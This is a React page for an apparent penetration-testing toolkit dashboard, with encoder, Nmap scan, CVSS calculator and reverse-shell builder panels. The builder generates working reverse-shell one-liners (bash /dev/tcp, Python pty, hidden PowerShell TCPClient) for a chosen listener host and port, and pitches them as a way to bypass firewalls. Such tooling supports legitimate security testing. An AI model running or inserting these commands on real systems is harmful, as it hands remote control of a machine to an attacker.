'use client';

import React, { useState } from 'react';
import api from '../../services/api';
import { Shield, Eye, ShieldAlert, Cpu, Hash, Terminal } from 'lucide-react';

export default function ToolsDashboardPage() {
  const [activeTool, setActiveTool] = useState<'encoder' | 'nmap' | 'cvss' | 'reverseshell'>('encoder');

  // Encoders/Decoders
  const [encodeInput, setEncodeInput] = useState('');
  const [encodeOutput, setEncodeOutput] = useState('');
  
  const handleEncodeDecode = (action: 'b64e' | 'b64d' | 'urle' | 'urld') => {
    try {
      if (action === 'b64e') setEncodeOutput(btoa(encodeInput));
      else if (action === 'b64d') setEncodeOutput(atob(encodeInput));
      else if (action === 'urle') setEncodeOutput(encodeURIComponent(encodeInput));
      else if (action === 'urld') setEncodeOutput(decodeURIComponent(encodeInput));
    } catch {
      setEncodeOutput('✗ Conversion operation failed. Verify encoding syntax.');
    }
  };

  // Nmap Scan
  const [scanTarget, setScanTarget] = useState('');
  const [scanOutput, setScanOutput] = useState<any>(null);
  const [scanning, setScanning] = useState(false);

  const handleNmapScan = async (e: React.FormEvent) => {
    e.preventDefault();
    setScanning(true);
    setScanOutput(null);
    try {
      const res = await api.post('/tools/nmap', { target: scanTarget });
      setScanOutput(res.data);
    } catch (err: any) {
      alert(err.response?.data?.error || 'Nmap scan failed');
    } finally {
      setScanning(false);
    }
  };

  // CVSS base metrics
  const [cvssMetrics, setCvssMetrics] = useState({
    AV: 'N', AC: 'L', PR: 'N', UI: 'N', S: 'U', C: 'H', I: 'H', A: 'H'
  });
  const [cvssResult, setCvssResult] = useState<any>(null);

  const handleCalculateCvss = async () => {
    try {
      const res = await api.post('/tools/cvss', cvssMetrics);
      setCvssResult(res.data);
    } catch (e) {
      console.error(e);
    }
  };

  // Reverse Shell builder
  const [shellIp, setShellIp] = useState('10.10.10.10');
  const [shellPort, setShellPort] = useState('4444');
  const [shellLang, setShellLang] = useState('bash');

  const getShellCmd = () => {
    if (shellLang === 'bash') return `bash -i >& /dev/tcp/${shellIp}/${shellPort} 0>&1`;
    if (shellLang === 'python') return `python -c 'import socket,os,pty;s=socket.socket();s.connect(("${shellIp}",${shellPort}));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'`;
    if (shellLang === 'powershell') return `powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("${shellIp}",${shellPort});...`;
    return '';
  };

  return (
    <div className="min-h-screen bg-bg-primary text-text-primary flex flex-col">
      {/* Header */}
      <header className="border-b border-border-glass bg-bg-secondary/90 sticky top-0 z-50">
        <div className="max-w-7xl mx-auto px-6 h-16 flex items-center justify-between">
          <a href="/dashboard" className="flex items-center gap-2 text-xl font-bold tracking-wider font-mono">
            <Shield className="w-6 h-6 text-neon-blue" />
            SECURE<span className="text-neon-blue">AXIS</span>
          </a>
          <a href="/dashboard" className="text-sm hover:text-neon-blue transition-colors">Back to Dashboard</a>
        </div>
      </header>

      {/* Split Side panels */}
      <div className="flex-1 max-w-7xl mx-auto px-6 py-10 w-full grid grid-cols-1 lg:grid-cols-4 gap-8">
        {/* Menu selections */}
        <div className="glass-panel p-5 rounded-xl self-start space-y-2">
          <h3 className="text-xs font-bold text-text-muted uppercase tracking-widest mb-4">Payload Outpost</h3>
          <button
            onClick={() => setActiveTool('encoder')}
            className={`w-full text-left text-xs px-3 py-2.5 rounded flex items-center gap-2 transition-all ${
              activeTool === 'encoder' ? 'bg-neon-blue/10 text-neon-blue font-bold border-l-2 border-neon-blue' : 'text-text-secondary hover:bg-bg-tertiary/20'
            }`}
          >
            <Eye className="w-4 h-4" /> Encoder / Decoder
          </button>
          <button
            onClick={() => setActiveTool('nmap')}
            className={`w-full text-left text-xs px-3 py-2.5 rounded flex items-center gap-2 transition-all ${
              activeTool === 'nmap' ? 'bg-neon-blue/10 text-neon-blue font-bold border-l-2 border-neon-blue' : 'text-text-secondary hover:bg-bg-tertiary/20'
            }`}
          >
            <Terminal className="w-4 h-4" /> Port Scanner (Nmap)
          </button>
          <button
            onClick={() => setActiveTool('cvss')}
            className={`w-full text-left text-xs px-3 py-2.5 rounded flex items-center gap-2 transition-all ${
              activeTool === 'cvss' ? 'bg-neon-blue/10 text-neon-blue font-bold border-l-2 border-neon-blue' : 'text-text-secondary hover:bg-bg-tertiary/20'
            }`}
          >
            <ShieldAlert className="w-4 h-4" /> CVSS Base Calculator
          </button>
          <button
            onClick={() => setActiveTool('reverseshell')}
            className={`w-full text-left text-xs px-3 py-2.5 rounded flex items-center gap-2 transition-all ${
              activeTool === 'reverseshell' ? 'bg-neon-blue/10 text-neon-blue font-bold border-l-2 border-neon-blue' : 'text-text-secondary hover:bg-bg-tertiary/20'
            }`}
          >
            <Cpu className="w-4 h-4" /> Reverse Shell Builder
          </button>
        </div>

        {/* Console Workspace */}
        <div className="lg:col-span-3">
          {activeTool === 'encoder' && (
            <div className="glass-panel p-6 rounded-xl space-y-6">
              <div>
                <h3 className="text-lg font-bold font-mono text-neon-blue uppercase mb-2">Cryptographic Encoder</h3>
                <p className="text-xs text-text-secondary">Convert payloads parameters structure cleanly between Base64 and URL encoders formats.</p>
              </div>
              <div className="grid grid-cols-1 md:grid-cols-2 gap-6">
                <div>
                  <label className="block text-xxs font-bold text-text-muted uppercase mb-2">Source Buffer</label>
                  <textarea
                    rows={6}
                    value={encodeInput}
                    onChange={(e) => setEncodeInput(e.target.value)}
                    placeholder="Enter plain text payload..."
                    className="w-full bg-bg-tertiary border border-border-glass rounded p-3 text-xs text-white focus:outline-none focus:border-neon-blue font-mono"
                  ></textarea>
                </div>
                <div>
                  <label className="block text-xxs font-bold text-text-muted uppercase mb-2">Processed Output</label>
                  <textarea
                    rows={6}
                    readOnly
                    value={encodeOutput}
                    placeholder="Resulting hash..."
                    className="w-full bg-bg-primary border border-border-glass rounded p-3 text-xs text-neon-green focus:outline-none font-mono"
                  ></textarea>
                </div>
              </div>
              <div className="flex flex-wrap gap-3 pt-2">
                <button onClick={() => handleEncodeDecode('b64e')} className="btn-cyber-primary px-4 py-2 rounded text-xs font-bold">Base64 Encode</button>
                <button onClick={() => handleEncodeDecode('b64d')} className="btn-cyber-secondary px-4 py-2 rounded text-xs font-bold">Base64 Decode</button>
                <button onClick={() => handleEncodeDecode('urle')} className="btn-cyber-primary px-4 py-2 rounded text-xs font-bold">URL Encode</button>
                <button onClick={() => handleEncodeDecode('urld')} className="btn-cyber-secondary px-4 py-2 rounded text-xs font-bold">URL Decode</button>
              </div>
            </div>
          )}

          {activeTool === 'nmap' && (
            <div className="glass-panel p-6 rounded-xl space-y-6">
              <div>
                <h3 className="text-lg font-bold font-mono text-neon-purple uppercase mb-2">Nmap Port Scanner</h3>
                <p className="text-xs text-text-secondary">Execute diagnostic SYN scans targeting remote host connection metrics endpoints.</p>
              </div>
              <form onSubmit={handleNmapScan} className="flex gap-3">
                <input
                  type="text"
                  required
                  value={scanTarget}
                  onChange={(e) => setScanTarget(e.target.value)}
                  placeholder="10.10.12.55 or scanme.nmap.org"
                  className="flex-1 bg-bg-tertiary border border-border-glass rounded px-4 py-2.5 text-xs text-white focus:outline-none focus:border-neon-blue font-mono"
                />
                <button type="submit" disabled={scanning} className="btn-cyber-primary px-6 rounded text-xs font-bold">
                  {scanning ? 'Scanning...' : 'Run Port Scan'}
                </button>
              </form>

              {scanOutput && (
                <div className="bg-black border border-border-glass rounded p-5 font-mono text-xs space-y-3">
                  <p className="text-neon-green">{scanOutput.summary}</p>
                  <table className="w-full text-left text-xxs text-text-secondary">
                    <thead>
                      <tr className="border-b border-white/10 pb-2 text-text-muted">
                        <th>PORT</th>
                        <th>STATE</th>
                        <th>SERVICE</th>
                      </tr>
                    </thead>
                    <tbody>
                      {scanOutput.ports.map((p: any, idx: number) => (
                        <tr key={idx} className="border-b border-white/5 py-2">
                          <td className="text-white font-bold">{p.port}/tcp</td>
                          <td className={p.state === 'open' ? 'text-neon-green' : 'text-neon-pink'}>{p.state}</td>
                          <td>{p.service}</td>
                        </tr>
                      ))}
                    </tbody>
                  </table>
                </div>
              )}
            </div>
          )}

          {activeTool === 'cvss' && (
            <div className="glass-panel p-6 rounded-xl space-y-6">
              <div>
                <h3 className="text-lg font-bold font-mono text-neon-blue uppercase mb-2">CVSS v3.1 Calculator</h3>
                <p className="text-xs text-text-secondary">Calculate base severity ratings using standardized threat vulnerability vector weights.</p>
              </div>
              
              <div className="grid grid-cols-1 md:grid-cols-2 gap-6">
                <div className="space-y-4">
                  {/* AV */}
                  <div>
                    <label className="block text-xxs font-bold text-text-muted uppercase mb-1">Attack Vector (AV)</label>
                    <select
                      value={cvssMetrics.AV}
                      onChange={(e) => setCvssMetrics({ ...cvssMetrics, AV: e.target.value })}
                      className="bg-bg-tertiary border border-border-glass text-xs rounded p-2 text-white w-full"
                    >
                      <option value="N">Network (N)</option>
                      <option value="A">Adjacent (A)</option>
                      <option value="L">Local (L)</option>
                      <option value="P">Physical (P)</option>
                    </select>
                  </div>
                  {/* Scope */}
                  <div>
                    <label className="block text-xxs font-bold text-text-muted uppercase mb-1">Scope (S)</label>
                    <select
                      value={cvssMetrics.S}
                      onChange={(e) => setCvssMetrics({ ...cvssMetrics, S: e.target.value })}
                      className="bg-bg-tertiary border border-border-glass text-xs rounded p-2 text-white w-full"
                    >
                      <option value="U">Unchanged (U)</option>
                      <option value="C">Changed (C)</option>
                    </select>
                  </div>
                  {/* Confidentiality */}
                  <div>
                    <label className="block text-xxs font-bold text-text-muted uppercase mb-1">Confidentiality (C)</label>
                    <select
                      value={cvssMetrics.C}
                      onChange={(e) => setCvssMetrics({ ...cvssMetrics, C: e.target.value })}
                      className="bg-bg-tertiary border border-border-glass text-xs rounded p-2 text-white w-full"
                    >
                      <option value="N">None (N)</option>
                      <option value="L">Low (L)</option>
                      <option value="H">High (H)</option>
                    </select>
                  </div>
                </div>

                <div className="bg-bg-secondary border border-border-glass rounded-lg p-6 flex flex-col justify-center items-center text-center">
                  <span className="block text-xxs font-bold text-text-muted uppercase tracking-wider mb-2">CVSS Base Score</span>
                  {cvssResult ? (
                    <div>
                      <h4 className="text-5xl font-extrabold font-mono text-neon-pink mb-2">{cvssResult.score}</h4>
                      <span className="text-xs uppercase tracking-widest font-bold text-white px-3 py-1 rounded bg-neon-pink/20 border border-neon-pink">{cvssResult.severity}</span>
                      <p className="text-xxs text-text-muted mt-4 font-mono select-all">{cvssResult.vectorString}</p>
                    </div>
                  ) : (
                    <p className="text-xs text-text-muted">Configure metrics weights and execute verification calculation.</p>
                  )}
                  <button onClick={handleCalculateCvss} className="btn-cyber-primary px-6 py-2.5 rounded text-xs font-bold mt-6">Compute Score</button>
                </div>
              </div>
            </div>
          )}

          {activeTool === 'reverseshell' && (
            <div className="glass-panel p-6 rounded-xl space-y-6">
              <div>
                <h3 className="text-lg font-bold font-mono text-neon-blue uppercase mb-2">Reverse Shell Listener Builder</h3>
                <p className="text-xs text-text-secondary">Generate connection listener commands to bypass firewalls and establish diagnostic channels.</p>
              </div>

              <div className="grid grid-cols-1 md:grid-cols-3 gap-4">
                <div>
                  <label className="block text-xxs font-bold text-text-muted uppercase mb-1">LHOST IP Address</label>
                  <input
                    type="text"
                    value={shellIp}
                    onChange={(e) => setShellIp(e.target.value)}
                    placeholder="10.10.10.10"
                    className="w-full bg-bg-tertiary border border-border-glass rounded p-2 text-xs text-white focus:outline-none focus:border-neon-blue font-mono"
                  />
                </div>
                <div>
                  <label className="block text-xxs font-bold text-text-muted uppercase mb-1">LPORT Connection</label>
                  <input
                    type="text"
                    value={shellPort}
                    onChange={(e) => setShellPort(e.target.value)}
                    placeholder="4444"
                    className="w-full bg-bg-tertiary border border-border-glass rounded p-2 text-xs text-white focus:outline-none focus:border-neon-blue font-mono"
                  />
                </div>
                <div>
                  <label className="block text-xxs font-bold text-text-muted uppercase mb-1">Language shell</label>
                  <select
                    value={shellLang}
                    onChange={(e) => setShellLang(e.target.value)}
                    className="bg-bg-tertiary border border-border-glass text-xs rounded p-2 text-white w-full"
                  >
                    <option value="bash">Bash Listener</option>
                    <option value="python">Python Command</option>
                    <option value="powershell">PowerShell command</option>
                  </select>
                </div>
              </div>

              <div className="bg-black border border-border-glass rounded p-4">
                <label className="block text-xxs font-bold text-text-muted uppercase mb-2">Payload Command String</label>
                <pre className="text-xs text-neon-green font-mono whitespace-pre-wrap select-all leading-relaxed">
                  {getShellCmd()}
                </pre>
              </div>
            </div>
          )}
        </div>
      </div>
    </div>
  );
}
